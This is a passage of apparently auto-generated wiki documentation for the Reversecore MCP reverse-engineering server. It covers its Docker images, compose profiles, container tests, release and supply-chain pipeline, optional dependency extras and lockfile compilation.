- **`compiler-toolchain`**: Built on `python:3.12-slim-bookworm`, installing compilation headers, Clang 16, LLD, and build utilities [Dockerfile.base:27-64]().
- **`compiler-yara`**: Clones and builds VirusTotal YARA from source (`v4.3.1`) to ensure exact binary compatibility with `yara-python` wheels [Dockerfile.base:69-83]().
- **`compiler-r2`**: Clones and compiles `radare2` (`v6.0.4`) into `/opt/radare2` with dynamic linker configuration (`/etc/ld.so.conf.d/radare2.conf`) [Dockerfile.base:88-101]().
- **`compiler-r2ghidra`**: Sequentially depends on `compiler-r2`, compiling the embedded `r2ghidra` decompiler engine against the exact `radare2` headers [Dockerfile.base:106-119]().
- **`compiler-pip`**: Sets up `/opt/venv`, configures Clang C++20 standard library environments (`libc++`), and installs hash-locked Python requirements from `requirements.txt` via pip cache mounts [Dockerfile.base:124-142](). Finally, `pip` is uninstalled from the virtual environment to minimize runtime supply-chain attack surfaces.

```mermaid
graph TD
    Toolchain["compiler-toolchain\nDockerfile.base:27"] --> Yara["compiler-yara\nDockerfile.base:69"]
    Toolchain --> R2["compiler-r2\nDockerfile.base:88"]
    R2 --> R2Ghidra["compiler-r2ghidra\nDockerfile.base:106"]
    Toolchain --> Pip["compiler-pip\nDockerfile.base:124"]
    Yara --> FinalBase["base\nDockerfile.base:146"]
    R2Ghidra --> FinalBase
    Pip --> FinalBase

    subImage["Natural Language Space to Code Entity Space"]
    classDef default stroke:#000,fill:#fff;
```
*Figure 7.2.1: Multi-stage parallel build dependency flow in `Dockerfile.base`.*

Sources: [Dockerfile.base:1-230](), [scripts/check-docker-requirements-sync.sh:1-66]()

---

## 2. Lightweight Runtime Container (`Dockerfile`)

The production runtime container (`Dockerfile`) inherits directly from the versioned base image (`ghcr.io/sjkim1127/reversecore_mcp/base`) [Dockerfile:23-26](). Because all compilation, native tool installation, and Python dependency resolution occur within the base image, cold build times for code-only modifications are reduced from ~12 minutes to under 60 seconds.

Key characteristics of the runtime image include:
- **Application Layout**: Copies static resources (`resources/`, `templates/`), script wrappers (`scripts/`), and the MCP source tree (`reversecore_mcp/`) [Dockerfile:40-60]().
- **Privilege Separation**: Switches execution context to a non-root user (`appuser`) created during base image provisioning [Dockerfile:61-62]().
- **Health Checks**: Implements a robust `HEALTHCHECK` directive that verifies operational readiness based on the active transport mode (`MCP_TRANSPORT`). In HTTP mode, it tests local socket connectivity on `127.0.0.1` [Dockerfile:66-70]().

```mermaid
graph TD
    BaseImage["ghcr.io/sjkim1127/reversecore_mcp/base\nDockerfile:23"] --> AppDir["WORKDIR /app\nDockerfile:40"]
    AppDir --> CopyStatic["COPY resources/ templates/\nDockerfile:43"]
    CopyStatic --> UpgradeDebian["apt-get upgrade security updates\nDockerfile:51"]
    UpgradeDebian --> CopySrc["COPY scripts/ reversecore_mcp/\nDockerfile:58"]
    CopySrc --> NonRoot["USER appuser\nDockerfile:62"]
    NonRoot --> Health["HEALTHCHECK socket validation\nDockerfile:69"]
    Health --> Entry["CMD python -m reversecore_mcp.server\nDockerfile:72"]
```
*Figure 7.2.2: Runtime container build and initialization sequence.*

Sources: [Dockerfile:1-72]()

---

## 3. Multi-Architecture Compose Profiles (`docker-compose.yml`)

Local orchestration and container deployments are managed via `docker-compose.yml`, which defines profiles for `x86_64` (Intel/AMD) and `arm64` (Apple Silicon) architectures alongside a sidecar `redis` service for result caching and task queuing [docker-compose.yml:1-100]().

| Service Name | Profile Group | Base Dockerfile | Security Controls / Resource Limits |
| :--- | :--- | :--- | :--- |
| `reversecore-mcp` | `default`, `x86` | `Dockerfile` | `cpus: '2.0'`, `memory: 4G`, `pids: 256`, `no-new-privileges:true`, loopback port binding `127.0.0.1` [docker-compose.yml:21-64]() |
| `reversecore-mcp-arm64` | `arm64`, `macos` | `Dockerfile` | `cpus: '2.0'`, `memory: 4G`, `pids: 256`, `no-new-privileges:true`, loopback port binding `127.0.0.1` [docker-compose.yml:21-76]() |
| `redis` | `default`, `x86`, `arm64`, `macos` | `redis:7-alpine` | Internal Compose network access only (no host port exposure), `pids: 128`, healthcheck ping [docker-compose.yml:79-100]() |

```mermaid
graph TD
    Host["Host Machine / Client"] -->|HTTP / Loopback Port 8000| MCP["reversecore-mcp\ndocker-compose.yml:54"]
    MCP -->|Internal Compose Network| Redis["redis:7-alpine\ndocker-compose.yml:79"]
    Volume1["./workspace:/app/workspace"] -.-> MCP
    Volume2["./rules:/app/rules"] -.-> MCP

    subComp["Compose Orchestration Space"]
    classDef default stroke:#000,fill:#fff;
```
*Figure 7.2.3: Network topology and volume mounting in `docker-compose.yml`.*

Sources: [docker-compose.yml:1-100](), [scripts/run-docker.sh:1-134]()

---

## 4. Container Smoke Testing (`smoke_test.py`)

Prior to publishing or deploying container images, `scripts/smoke_test.py` executes a rigorous 26-layer verification suite [scripts/smoke_test.py:1-37](). The script asserts that the container image is completely functional and free of regressions.

Key validation layers enforced by `smoke_test.py`:
- **Layer 1-3**: Module import sweeps, CLI binary execution, and Python package binding inspections [scripts/smoke_test.py:7-9]().
- **Layer 5-6**: Mandatory tool name assertions (`REQUIRED_TOOL_NAMES`) ensuring at least 133 tools (`MIN_REQUIRED_TOOLS = 133`) and 10 prompts are registered [scripts/smoke_test.py:10-12, 63-64]().
- **Layer 7**: Security boundary and path traversal checks [scripts/smoke_test.py:13]().
- **Layer 11**: Radare2 deep verification (disassembly output, xref resolution, and `r2ghidra` decompiler binding checks) [scripts/smoke_test.py:17]().
- **Layer 16**: Full JSON-RPC 2.0 MCP wire protocol handshake over a live subprocess server (`initialize` → `initialized` → `tools/list` → `tools/call`) [scripts/smoke_test.py:22-23]().

Sources: [scripts/smoke_test.py:1-171]()

---

## 5. Strict Docker End-to-End Validation

In addition to internal container smoke tests, CI/CD pipelines run dedicated end-to-end integration scripts to verify HTTP server responsiveness, multipart file uploads, and session stability.

- **`scripts/test-e2e-upload-analyze.py`**: Simulates multipart file uploads to `/upload`, resolves the sanitized workspace file path, and executes MCP analysis tools (`run_file`, `run_strings`, etc.) [scripts/test-e2e-upload-analyze.py:1-183]().
- **`scripts/test-container-resilience.py`**: Conducts concurrent health checks (20 parallel requests), establishes multiple concurrent MCP HTTP/SSE client sessions (`streamable_http_client`), and asserts that response latency remains below 2.0 seconds [scripts/test-container-resilience.py:1-89]().
- **`scripts/test-mcp-docker-tools.py`**: Verifies core tool availability (`get_server_health`, `list_workspace`, `run_file`, `run_strings`) against a running container HTTP endpoint [scripts/test-mcp-docker-tools.py:1-150]().

Sources: [.github/workflows/main.yml:1-183](), [scripts/test-e2e-upload-analyze.py:1-183](), [scripts/test-container-resilience.py:1-89](), [scripts/test-mcp-docker-tools.py:1-150]()

---

# Page: Release Process — PyPI, OCI, MCP Registry, and Supply Chain Security

# Release Process — PyPI, OCI, MCP Registry, and Supply Chain Security

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/dependabot.yml](.github/dependabot.yml)
- [.github/workflows/compose-validation.yml](.github/workflows/compose-validation.yml)
- [.github/workflows/nightly-fuzz.yml](.github/workflows/nightly-fuzz.yml)
- [.github/workflows/pages.yml](.github/workflows/pages.yml)
- [.github/workflows/release-metadata.yml](.github/workflows/release-metadata.yml)
- [.github/workflows/release.yml](.github/workflows/release.yml)
- [.github/workflows/scorecard.yml](.github/workflows/scorecard.yml)
- [.github/workflows/strict-e2e.yml](.github/workflows/strict-e2e.yml)
- [docs/RELEASING.md](docs/RELEASING.md)
- [reversecore_mcp/py.typed](reversecore_mcp/py.typed)
- [scripts/check_release_metadata.py](scripts/check_release_metadata.py)

</details>



## Purpose and Scope
This page covers the end-to-end release automation and supply chain security infrastructure for Reversecore MCP. It details tag-triggered CI/CD workflows, metadata synchronization across packaging ecosystems, PyPI Trusted Publishing via OpenID Connect (OIDC), multi-architecture OCI image generation on GitHub Container Registry (`ghcr.io`), publication to the official Model Context Protocol (MCP) Registry, keyless artifact signing, SBOM generation (CycloneDX and SPDX), SLSA provenance, and pre-release metadata validation.

Sources: [.github/workflows/release.yml:1-201](), [docs/RELEASING.md:1-111]()

---

## 1. Release Workflow & Execution Pipeline
The release lifecycle is governed by `.github/workflows/release.yml` and is triggered exclusively by semver-compliant tag pushes matching `v*.*.*` [.github/workflows/release.yml:3-7](). 

To prevent out-of-band or dangling releases, the `build` job executes a strict branch validation step ensuring the tagged commit is an ancestor of the `main` branch [.github/workflows/release.yml:31-39](). The workflow jobs execute in a directed acyclic graph (DAG): the `build` job generates and validates Python distributions and Software Bill of Materials (SBOMs), followed by parallel execution of `publish-pypi` and `publish-oci`. Once both distribution channels succeed, `publish-mcp-registry` pushes registry metadata, culminating in GitHub Release creation.

```mermaid
graph TD
    Trigger["Push Tag v*.*.*"] --> BuildJob["Job: build [.github/workflows/release.yml:20-85]"]
    BuildJob --> CheckMeta["python scripts/check_release_metadata.py [.github/workflows/release.yml:46-47]"]
    CheckMeta --> BuildDist["python -m build [.github/workflows/release.yml:52-53]"]
    BuildDist --> GenSBOM["Anchore SBOM Action CycloneDX/SPDX [.github/workflows/release.yml:66-84]"]
    GenSBOM --> PublishPyPI["Job: publish-pypi [.github/workflows/release.yml:86-108]"]
    GenSBOM --> PublishOCI["Job: publish-oci [.github/workflows/release.yml:109-164]"]
    PublishPyPI --> PublishMCP["Job: publish-mcp-registry [.github/workflows/release.yml:165-201]"]
    PublishOCI --> PublishMCP
```
*Figure 1: Release workflow job orchestration and dependency flow.*

Sources: [.github/workflows/release.yml:1-201]()

---

## 2. Metadata Synchronization and Validation
Reversecore MCP synchronizes package identifiers, versions, and ownership markers across four distinct configuration surfaces. The validation script `scripts/check_release_metadata.py` enforces consistency prior to publication.

```mermaid
graph LR
    PyProject["pyproject.toml [.github/workflows/release-metadata.yml:7]"] --> CheckScript["validate_release_metadata() [scripts/check_release_metadata.py:51-121]"]
    InitPy["reversecore_mcp/__init__.py [scripts/check_release_metadata.py:30-40]"] --> CheckScript
    ServerJSON["server.json [scripts/check_release_metadata.py:66]"] --> CheckScript
    Readme["PYPI_README.md [scripts/check_release_metadata.py:101]"] --> CheckScript
    Dockerfile["Dockerfile [scripts/check_release_metadata.py:108]"] --> CheckScript
    CheckScript --> ValidationResult["Exit Code 0 / Error List [scripts/check_release_metadata.py:132-141]"]
```
*Figure 2: Metadata synchronization linking code entities to release validation checks.*

The synchronization checks performed by `validate_release_metadata` include:
1. Verifying `project.name` in `pyproject.toml` equals `reversecore-mcp` [scripts/check_release_metadata.py:57-58]().
2. Asserting that `reversecore_mcp.__version__` parsed from `__init__.py` matches `pyproject.toml` version [scripts/check_release_metadata.py:60-64]().
3. Checking `server.json` schema properties, specifically that package identifiers for PyPI and OCI match expected patterns [scripts/check_release_metadata.py:66-100]().
4. Confirming that `PYPI_README.md` contains the mandatory ownership marker `<!-- mcp-name: io.github.sjkim1127/reversecore-mcp -->` [scripts/check_release_metadata.py:101-106]().
5. Ensuring `Dockerfile` defines the OCI metadata label `io.modelcontextprotocol.server.name` [scripts/check_release_metadata.py:108-113]().

Sources: [scripts/check_release_metadata.py:1-145](), [.github/workflows/release-metadata.yml:1-113]()

---

## 3. Artifact Build, SBOM Generation, and Supply Chain Security
During the `build` job, Python source distributions and wheels are compiled using `python -m build` after installing release constraints from `requirements-release.txt` [.github/workflows/release.yml:49-54](). Distributions are verified using `twine check` [.github/workflows/release.yml:55-56]().

Supply chain provenance is established via dual-format SBOM generation using `anchore/sbom-action`:
* **CycloneDX JSON**: Emitted as `reversecore-mcp-${{ github.ref_name }}.cdx.json` [.github/workflows/release.yml:66-74]().
* **SPDX JSON**: Emitted as `reversecore-mcp-${{ github.ref_name }}.spdx.json` [.github/workflows/release.yml:76-84]().

For OCI images, the `publish-oci` job uses Docker Buildx to cross-compile multi-architecture container images (`linux/amd64`, `linux/arm64`) with `provenance: mode=max` and integrated container SBOM emission [.github/workflows/release.yml:140-164](). The base image reference is pinned dynamically by inspecting the immutable digest of `ghcr.io/sjkim1127/reversecore_mcp/base` [.github/workflows/release.yml:143-148]().

Sources: [.github/workflows/release.yml:49-164]()

---

## 4. Keyless Publishing — PyPI Trusted Publishing and MCP Registry OIDC
To eliminate long-lived secret rotation risks, the release pipeline relies entirely on OpenID Connect (OIDC) keyless exchange:

* **PyPI Trusted Publishing**: The `publish-pypi` job requests an OIDC token (`permissions: id-token: write`) and authenticates against PyPI via `pypa/gh-action-pypi-publish` [.github/workflows/release.yml:93-108](). The PyPI project environment is pre-configured with a pending Trusted Publisher link tied to `sjkim1127/Reversecore_MCP`, workflow `release.yml`, and environment `pypi` [docs/RELEASING.md:12-27]().
* **MCP Registry Publication**: The `publish-mcp-registry` job downloads the official `mcp-publisher` binary, authenticates using GitHub OIDC (`mcp-publisher login github-oidc`), and publishes server metadata under the `io.github.sjkim1127/reversecore-mcp` namespace [.github/workflows/release.yml:179-191](). Transient network failures during registry sync are mitigated by an automated retry loop [.github/workflows/release.yml:196-201]().

Sources: [.github/workflows/release.yml:86-201](), [docs/RELEASING.md:1-38]()

---

## 5. Version Policy and Release Checklist
Reversecore MCP adheres to Semantic Versioning (`MAJOR.MINOR.PATCH`) [docs/RELEASING.md:78-89]():
* **MAJOR**: Incompatible MCP tool schemas, removed tool endpoints, or breaking configuration behavior.
* **MINOR**: Backward-compatible tool additions, capability extensions, or documented configuration schema additions.
* **PATCH**: Backward-compatible bug fixes, security hardening, dependency updates, and documentation modifications.

### Pre-Release Verification Checklist
Before creating and pushing an annotated release tag, release operators must execute and verify the criteria defined in [docs/RELEASING.md:63-76]():
* Run `python scripts/check_release_metadata.py` to ensure complete metadata synchronization.
* Confirm all unit, integration, and E2E test suites pass successfully under pytest.
* Execute static analysis and security scanning via `mypy reversecore_mcp/` and `bandit -r reversecore_mcp/ -c pyproject.toml -ll`.
* Verify container compose validation profiles (`docker compose --profile x86 config --quiet`) [.github/workflows/compose-validation.yml:23-43]().
* Verify working tree cleanliness and tag exact correspondence to `project.version` [docs/RELEASING.md:76]().

Sources: [docs/RELEASING.md:45-111](), [.github/workflows/compose-validation.yml:1-54]()

---

# Page: Dependency Management and Build System

# Dependency Management and Build System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [pyproject.toml](pyproject.toml)
- [requirements-core.txt](requirements-core.txt)
- [requirements-dev.txt](requirements-dev.txt)
- [requirements-runtime.in](requirements-runtime.in)
- [requirements-runtime.txt](requirements-runtime.txt)
- [requirements.txt](requirements.txt)
- [scripts/compile-requirements.sh](scripts/compile-requirements.sh)

</details>



## Purpose and Scope
This page provides a high-level overview of the dependency management and build system used by the Reversecore MCP project. The project relies on standard modern Python packaging standards defined in `pyproject.toml` [pyproject.toml:1-247]() and a deterministic `uv`-driven pipeline implemented in `scripts/compile-requirements.sh` [scripts/compile-requirements.sh:1-57]() to guarantee repeatable, secure, and cross-platform installation of binary reverse engineering toolchains.

For granular technical details on project metadata, CLI entrypoints, and the individual optional dependency groups, see [Package Structure and Optional Extras](#8.1). For details on the universal lockfile compilation workflow, artifact hashes, and static analysis configurations (`ruff`, `mypy`, `bandit`), see [Lockfile Compilation and Tooling Configuration](#8.2).

```mermaid
graph TD
    PT["pyproject.toml"] -->| "--all-extras --universal" | CC["scripts/compile-requirements.sh"]
    CC --> RT["requirements.txt"]
    CC --> RR["requirements-runtime.txt"]
    CC --> RC["requirements-core.txt"]
    CC --> TC["requirements-toolchain.txt"]
    
    sub: "Code Entity Space"
    classDef file fill:#fff,stroke:#333,stroke-width:1px;
    class PT,CC,RT,RR,RC,TC file;
```
*Figure 8.1: High-level dependency compilation and artifact generation pipeline.*

Sources: [pyproject.toml:1-247](), [scripts/compile-requirements.sh:1-57](), [requirements.txt:1-118](), [requirements-runtime.in:1-78]()

---

## 8.1. Package Structure and Optional Extras
The project package structure is rooted in `pyproject.toml` [pyproject.toml:1-247](), utilizing the `setuptools` build backend (`setuptools.build_meta`) [pyproject.toml:1-3](). It exposes primary command-line executables through `[project.scripts]` (such as `reversecore-mcp` mapped to `reversecore_mcp.server:main` and `reversecore-setup` mapped to `reversecore_mcp.setup:main`) [pyproject.toml:83-86](). 

To accommodate diverse deployment profiles—ranging from lightweight container runtimes to full local forensic workstations—the project defines 8 distinct optional dependency extras: `analysis`, `viz`, `cli`, `magic`, `http`, `emulation`, `forensics`, `full`, alongside a development group `dev` [pyproject.toml:87-167](). 

For full technical specifications, package breakdowns, and environment-specific constraints (such as Python version gating for `angr` or OS-specific bindings for `keystone-engine`), see [Package Structure and Optional Extras](#8.1).

```mermaid
graph TD
    PY["pyproject.toml"] --> AN["analysis extra"]
    PY --> VI["viz extra"]
    PY --> CL["cli extra"]
    PY --> MG["magic extra"]
    PY --> HT["http extra"]
    PY --> EM["emulation extra"]
    PY --> FO["forensics extra"]
    PY --> FU["full extra"]
    PY --> DV["dev extra"]

    AN -->|"pefile, lief, capstone, yara-python, flare-capa"| TO["TargetBinaries"]
    FO -->|"volatility3, scapy"| FO_SYS["ForensicArtifacts"]

    classDef code fill:#fff,stroke:#333,stroke-width:1px;
    class PY,AN,VI,CL,MG,HT,EM,FO,FU,DV,TO,FO_SYS code;
```
*Figure 8.2: Mapping of pyproject.toml optional extras to target modules.*

Sources: [pyproject.toml:1-247]()

---

## 8.2. Lockfile Compilation and Tooling Configuration
Lockfile generation and dependency hardening are managed through `scripts/compile-requirements.sh` [scripts/compile-requirements.sh:1-57](). Using `uv pip compile` with flags like `--generate-hashes`, `--universal`, and `--python-version 3.10`, the pipeline generates fully pinned, platform-agnostic artifact constraints [scripts/compile-requirements.sh:26-28](). These outputs include the master all-extras lock (`requirements.txt`) [pyproject.txt:1-118](), runtime-only constraints (`requirements-runtime.txt`) [requirements-runtime.in:1-78](), core package locks (`requirements-core.txt`) [requirements-core.txt:1-136](), and container toolchain manifests (`requirements-toolchain.txt`) [scripts/compile-requirements.sh:49-51]().

In addition to dependency pinning, `pyproject.toml` hosts the declarative static analysis and test configurations for `ruff` [pyproject.toml:179-208](), `mypy` [pyproject.toml:209-219](), `bandit` [pyproject.toml:221-224](), and `pytest` [pyproject.toml:225-235](). 

For comprehensive instructions on running the compilation script, handling cross-platform hashes, and integrating pre-commit linting gates, see [Lockfile Compilation and Tooling Configuration](#8.2).

```mermaid
graph TD
    SR["scripts/compile-requirements.sh"] -->|"uv pip compile"| RF["requirements.txt"]
    SR -->|"constraints filter"| RC["requirements-core.txt"]
    RF --> RF_VAL["ArtifactHashesAndPins"]
    RC --> RUN["ProductionRuntimeContainer"]

    classDef tools fill:#fff,stroke:#333,stroke-width:1px;
    class SR,RF,RC,RF_VAL,RUN tools;
```
*Figure 8.3: Script execution workflow producing verified lockfiles.*

Sources: [scripts/compile-requirements.sh:1-57](), [requirements.txt:1-118](), [requirements-core.txt:1-136](), [requirements-runtime.in:1-78]()

---

# Page: Package Structure and Optional Extras

# Package Structure and Optional Extras

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [PYPI_README.md](PYPI_README.md)
- [pyproject.toml](pyproject.toml)
- [requirements-core.txt](requirements-core.txt)
- [requirements-dev.txt](requirements-dev.txt)
- [requirements-runtime.in](requirements-runtime.in)
- [requirements-runtime.txt](requirements-runtime.txt)
- [requirements.txt](requirements.txt)
- [reversecore_mcp/__init__.py](reversecore_mcp/__init__.py)
- [scripts/compile-requirements.sh](scripts/compile-requirements.sh)
- [scripts/fetch_test_binaries.py](scripts/fetch_test_binaries.py)
- [server.json](server.json)
- [tests/unit/ci/test_fetch_test_binaries.py](tests/unit/ci/test_fetch_test_binaries.py)

</details>



## Purpose and Scope

This page details the project metadata, build backend configuration, command-line interface (CLI) entrypoints, and the eight optional dependency groups defined in `pyproject.toml` for `Reversecore_MCP`. It outlines how dependencies are structured, how setuptools manages the build process, and how optional analysis, visualization, CLI, magic, HTTP, emulation, forensics, and meta-extras are partitioned.

Sources: [pyproject.toml:1-143](), [scripts/compile-requirements.sh:1-57]()

---

## 1. Project Metadata and Build Backend

The project is configured using modern packaging standards via `pyproject.toml`. It employs `setuptools` as the build backend with declarative project metadata under the `[project]` table.

### Key Metadata Fields
- **Name & Version**: Identified as `reversecore-mcp` version `3.1.0` [pyproject.toml:6-7]().
- **Python Version Constraint**: Requires Python `>=3.10` [pyproject.toml:10]().
- **License**: Distributed under the `MIT` license [pyproject.toml:11]().
- **Build System**: Uses `setuptools>=77` and `wheel` with the `setuptools.build_meta` build backend [pyproject.toml:1-3]().
- **Package Discovery**: Configured to discover packages within `.` including `reversecore_mcp*` [pyproject.toml:172-174]().

```toml
[build-system]
requires = ["setuptools>=77", "wheel"]
build-backend = "setuptools.build_meta"

[project]
name = "reversecore-mcp"
version = "3.1.0"
requires-python = ">=3.10"
license = "MIT"
```

```mermaid
graph TD
    subcode["Code Entity Space"]
    PS[pyproject.toml] -->|Defines build-system| SB["setuptools.build_meta"]
    PS -->|Defines metadata| META["Project Metadata (reversecore-mcp 3.1.0)"]
    META -->|Discovers packages| PKG["reversecore_mcp/__init__.py"]
    SB -->|Builds wheel/sdist| WHL["Wheel Artifact"]

    Sources: [pyproject.toml:1-15], [reversecore_mcp/__init__.py:1-10]
```
Sources: [pyproject.toml:1-36], [pyproject.toml:169-178], [reversecore_mcp/__init__.py:1-10]

---

## 2. CLI Entrypoints

The project defines two primary command-line scripts under `[project.scripts]`, mapping terminal commands directly to internal Python module entrypoints:

- `reversecore-mcp`: Invokes `reversecore_mcp.server:main` to launch the Model Context Protocol server [pyproject.toml:83-84]().
- `reversecore-setup`: Invokes `reversecore_mcp.setup:main` to run the interactive installation and client auto-configuration wizard [pyproject.toml:83-85]().

```toml
[project.scripts]
reversecore-mcp = "reversecore_mcp.server:main"
reversecore-setup = "reversecore_mcp.setup:main"
```

```mermaid
graph TD
    subcode["CLI Execution Flow"]
    CLI1["reversecore-mcp"] -->|Calls| SMain["reversecore_mcp.server:main"]
    CLI2["reversecore-setup"] -->|Calls| SetupMain["reversecore_mcp.setup:main"]
    SMain -->|Initializes| Server["FastMCP Server Instance"]
    SetupMain -->|Configures| Client["AI Client Configuration Files"]

    Sources: [pyproject.toml:83-86]
```
Sources: [pyproject.toml:83-86]

---

## 3. Optional Dependency Groups

To balance lightweight deployments with fully-featured reverse engineering environments, `pyproject.toml` defines eight optional dependency groups. These can be installed individually or aggregated through the `full` meta-extra [pyproject.toml:87-142]().

| Optional Group | Target Domain | Key Constituent Packages |
|----------------|----------------|--------------------------|
| `analysis`     | Static & Dynamic Analysis | `pefile`, `lief`, `capstone`, `keystone-engine`, `yara-python`, `r2pipe`, `angr`, `flare-capa` [pyproject.toml:88-102]() |
| `viz`          | Graph & Chart Generation | `graphviz`, `networkx`, `matplotlib` [pyproject.toml:104-108]() |
| `cli`          | Terminal & Utilities | `psutil`, `requests`, `urllib3`, `typer`, `rich` [pyproject.toml:110-117]() |
| `magic`        | File Type Identification | `python-magic`, `python-magic-bin` (Windows) [pyproject.toml:119-122]() |
| `http`         | Rate Limiting & API Security | `slowapi` [pyproject.toml:124-126]() |
| `emulation`    | Fuzzing & Harnessing | `python-afl` [pyproject.toml:128-133]() |
| `forensics`    | Memory & Network Forensics | `volatility3`, `scapy` [pyproject.toml:135-138]() |
| `full`         | Meta-extra aggregating all groups | `reversecore-mcp[analysis,viz,cli,magic,http,emulation,forensics]` [pyproject.toml:140-142]() |

```mermaid
graph TD
    subcode["Optional Feature Architecture"]
    FullMeta["reversecore-mcp[full]"] --> A["analysis"]
    FullMeta --> V["viz"]
    FullMeta --> C["cli"]
    FullMeta --> M["magic"]
    FullMeta --> H["http"]
    FullMeta --> E["emulation"]
    FullMeta --> F["forensics"]

    A -->|Includes| LIEF["lief>=0.17.6"]
    A -->|Includes| YARA["yara-python>=4.5.4"]
    V -->|Includes| NX["networkx>=3.4.2"]
    F -->|Includes| VOL["volatility3>=2.4.0"]

    Sources: [pyproject.toml:87-142]
```
Sources: [pyproject.toml:87-142], [scripts/compile-requirements.sh:1-57]()

---

# Page: Lockfile Compilation and Tooling Configuration

# Lockfile Compilation and Tooling Configuration

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [AGENTS.md](AGENTS.md)
- [pyproject.toml](pyproject.toml)
- [requirements-core.txt](requirements-core.txt)
- [requirements-dev.txt](requirements-dev.txt)
- [requirements-runtime.in](requirements-runtime.in)
- [requirements-runtime.txt](requirements-runtime.txt)
- [requirements.txt](requirements.txt)
- [reversecore_mcp/core/resilience.py](reversecore_mcp/core/resilience.py)
- [reversecore_mcp/tools/malware/rop_builder.py](reversecore_mcp/tools/malware/rop_builder.py)
- [scripts/compile-requirements.sh](scripts/compile-requirements.sh)
- [tests/unit/core/test_resources.py](tests/unit/core/test_resources.py)
- [tests/unit/tools/malware/test_rop_builder.py](tests/unit/tools/malware/test_rop_builder.py)
- [tests/unit/tools/test_backward_compat_shims.py](tests/unit/tools/test_backward_compat_shims.py)

</details>



## Purpose and Scope

This page covers the dependency compilation pipeline, universal lockfile architecture, static analysis tooling configuration (`pyproject.toml`), and local hygiene enforcement via pre-commit hooks for the Reversecore MCP project. It details the execution flow of `scripts/compile-requirements.sh`, the structure and relationships of the generated lockfiles (`requirements.txt`, `requirements-runtime.txt`, `requirements-core.txt`, `requirements-toolchain.txt`, and `requirements-dev.txt`), and the integration of Ruff, Mypy, Bandit, and pre-commit checks.

---

## 1. The Lockfile Compilation Workflow (`scripts/compile-requirements.sh`)

Dependency management in Reversecore MCP relies on `uv` to compile universal, hash-verified lockfiles from `pyproject.toml` [pyproject.toml:1-247]() and input requirement manifests. The build script `scripts/compile-requirements.sh` automates this process across multiple distinct lock targets.

The compilation script executes the following key phases:
1. **Environment Verification**: Navigates to the project root and activates any existing `.venv` environment if present [scripts/compile-requirements.sh:4-12](). It verifies that `uv` is installed on the system PATH [scripts/compile-requirements.sh:16-19]().
2. **Universal All-Extras Compilation (`requirements.txt`)**: Compiles a fully pinned lockfile with all optional dependency extras enabled, targeting Python 3.10 with `--universal` and `--generate-hashes` [scripts/compile-requirements.sh:26-28](). It injects explicit constraint overrides for transitive packages [scripts/compile-requirements.sh:27-28]() and strips local absolute package paths post-compilation [scripts/compile-requirements.sh:30-39]().
3. **Targeted Sub-Locks Compilation**: Generates specialized locks including `requirements-runtime.txt` [scripts/compile-requirements.sh:41-43](), `requirements-core.txt` [scripts/compile-requirements.sh:45-47](), `requirements-toolchain.txt` [scripts/compile-requirements.sh:49-51](), and `requirements-release.txt` [scripts/compile-requirements.sh:53-55]().

```mermaid
graph TD
    sub5["Script Entry [scripts/compile-requirements.sh:1-12]()"] --> sub1["Check UV CLI [scripts/compile-requirements.sh:16-19]()"]
    sub1 --> sub2["Compile All-Extras Lock [scripts/compile-requirements.sh:26-28]()"]
    sub2 --> sub3["Post-Process Paths [scripts/compile-requirements.sh:30-39]()"]
    sub3 --> sub4["Compile Specialized Locks [scripts/compile-requirements.sh:41-55]()"]

    sub2 -.->|Reads| pt["Project Metadata [pyproject.toml:1-167]()"]
    sub2 -.->|Outputs| rt["Universal Lock [requirements.txt:1-5]()"]
    sub4 -.->|Reads| rin["Runtime Manifest [requirements-runtime.in:1-78]()"]
    sub4 -.->|Outputs| rrt["Runtime Lock [requirements-runtime.txt:1-5]()"]
    sub4 -.->|Outputs| rcore["Core Lock [requirements-core.txt:1-5]()"]

    classDef default stroke:#000,fill:#fff;
```
*Figure 1: Natural Language to Code Entity Space mapping for the lockfile compilation pipeline.*

Sources: `scripts/compile-requirements.sh:1-58`, `pyproject.toml:1-167`

---

## 2. Universal Lockfile Architecture and Manifests

Reversecore MCP maintains a split lockfile architecture to separate heavy development and reverse-engineering dependencies from minimal runtime container images. Every package in these lockfiles is pinned with SHA-256 artifact hashes to guarantee supply chain integrity.

### Manifest File Roles

- **`requirements.txt`**: Autogenerated universal lock containing all project extras (analysis, viz, cli, magic, http, emulation, forensics, and dev) [scripts/compile-requirements.sh:26-28](). Used as the primary constraint baseline (`-c requirements.txt`) for secondary compiles [scripts/compile-requirements.sh:47]().
- **`requirements-runtime.in` & `requirements-runtime.txt`**: Production-only manifest and lock file. Excludes development testing utilities (`pytest`, `mypy`, `ruff`, etc.) while retaining core server execution dependencies, FastMCP framework components [requirements-runtime.in:8-20](), and binary analysis tool bindings [requirements-runtime.in:44-55]().
- **`requirements-dev.txt`**: A thin inclusion wrapper (`-r requirements.txt`) that links the all-extras lock into development workflows without duplicating pin metadata [requirements-dev.txt:1-10]().
- **`requirements-core.txt`**: Compiled against `pyproject.toml` with `requirements.txt` applied as a constraint [scripts/compile-requirements.sh:45-47](), representing the core application package boundary.

```mermaid
graph TD
    pt["Project Configuration [pyproject.toml:1-167]()"] -->|uv pip compile| req["All-Extras Lock [requirements.txt:1-5]()"]
    
    rin["Runtime Manifest [requirements-runtime.in:1-78]()"] -->|"-c requirements.txt"| rrt["Runtime Lock [requirements-runtime.txt:1-5]()"]
    req -->|Constraint Source| rrt
    
    pt -->|"-c requirements.txt"| rcore["Core Lock [requirements-core.txt:1-5]()"]
    req -->|Constraint Source| rcore
    
    req -->|"-r requirements.txt"| rdev["Dev Requirements [requirements-dev.txt:1-10]()"]

    classDef default stroke:#000,fill:#fff;
```
*Figure 2: Natural Language to Code Entity Space mapping for the lockfile inclusion and constraint hierarchy.*

Sources: `requirements.txt:1-12`, `requirements-runtime.txt:1-5`, `requirements-runtime.in:1-79`, `requirements-core.txt:1-5`, `requirements-dev.txt:1-10`

---

## 3. Tooling Configuration in `pyproject.toml`

Static analysis, linting, formatting, and test execution parameters are centrally configured within `pyproject.toml`.

### Ruff Configuration

Ruff serves as the primary linter and formatter. The configuration targets Python 3.10 with a line length limit of 100 characters [pyproject.toml:179-181]() and excludes build/cache directories [pyproject.toml:182-188]().

